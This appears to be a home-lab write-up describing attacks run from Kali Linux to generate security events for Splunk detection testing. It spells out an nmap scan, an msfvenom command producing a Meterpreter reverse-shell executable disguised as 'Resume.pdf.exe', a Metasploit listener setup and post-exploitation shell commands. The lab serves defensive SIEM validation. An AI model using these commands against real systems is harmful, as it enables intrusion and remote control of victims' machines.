# 🔥 Kali Linux Attack Scenarios

This section documents the attack activities performed from Kali Linux to generate security events that Splunk can detect and analyze.

These attacks help validate log collection, correlation, and alerting capabilities of the SIEM.

## 🛠 Tools Used

- Nmap – Network scanning & service enumeration
- msfvenom – Malware payload generation
- msfconsole (Metasploit) – Exploitation & reverse shell access

## ⚡ Attack Scenario Steps

### 1️⃣ Network Scanning with Nmap

1. Check Nmap installation:

```bash
nmap -h
```

2. Scan the Windows machine to enumerate open ports and services:

```bash
nmap -A windows_ip -Pn
```

*Purpose: Identify vulnerable services and generate scan logs.*

### 2️⃣ Payload Creation using msfvenom

1. View help and available payloads :

```bash
msfvenom
msfvenom -l payloads
```

2. Generate a malicious executable (reverse shell):

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=<linux_ip> lport=4444 -f exe -o Resume.pdf.exe
```

3. Verify Payloads file :

```bash
file Resume.pdf.exe
```

### 3️⃣ Exploitation using Metasploit (msfconsole)

1. Open Metasploit :

```bash
msfconsole
```

2. Set up the handler for the reverse shell :

```bash
use exploit/multi/handler
options
set payload windows/x64/meterpreter/reverse_tcp
set lhost <linux_ip>
options
```

3. Start the exploit listner :

```bash
exploit
```

### 4️⃣ Post-Exploitation Actions

Once the session is active :

- Check meterpreter commands :

```bash
help
```

- Open a Windows command shell :

```bash
shell
```

- Run basic system commands :

```bash
net user
```

This action produces security events logs, such as:

- Process creation
- Suspicious executable launch
- Remote command execution
- Login attempts

These logs flow into Splunk for detection and correlation.

## ✔️ Result

Kali successfully generates attack traffic and malicious activity logs, enabling Splunk to monitor, detect, and alert on real-world threat behavior.